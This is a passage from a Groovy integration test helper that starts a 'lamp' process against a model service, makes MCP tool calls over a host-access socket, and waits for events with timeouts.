            ${INSTRUCTIONS}
            '''
        """.stripIndent())
    }

    private void start() {
        lamp = host.client.onEvent { events << it }.at(CliCommand.At.of(host.lampPath()).withModelService(checker.address()).withModel(MODEL).withModelKey(new CliCommand.Secret(KEY)))
        assert lamp.awaitRunning(Duration.ofSeconds(30))
    }

    /** One tool call, as pi makes it: MCP, on a connection that introduced itself first. */
    private Map useTool(String tool, Map arguments) {
        McpClient.initialized(hostAccessSocket()).withCloseable { it.call(tool, arguments) }
    }

    /** The host-access socket of the running lamp, under the short runtime directory. */
    private Path hostAccessSocket() {
        Files.list(host.runtime.resolve('oillamp')).withCloseable { lamps ->
            lamps.map { it.resolve('sockets/host/host-access.sock') }.filter { Files.exists(it) }.findFirst().orElseThrow() }
    }

    private <T extends LampEvent> T waitFor(Class<T> type, Closure<Boolean> which) {
        long until = System.nanoTime() + TimeUnit.SECONDS.toNanos(30)
        while (System.nanoTime() < until) {
            var found = events.find { type.isInstance(it) && which(it) }
            if (found != null) return (T) found
            Thread.sleep(20)
        }
        throw new AssertionError("no ${type.simpleName} within 30 seconds; heard ${events.collect { it.toString().take(200) }}")
    }

    private static void eventually(Closure<Boolean> condition) {
        long until = System.nanoTime() + TimeUnit.SECONDS.toNanos(10)
        while (System.nanoTime() < until) {
            if (condition()) return
            Thread.sleep(50)
        }
        assert condition()
    }
}
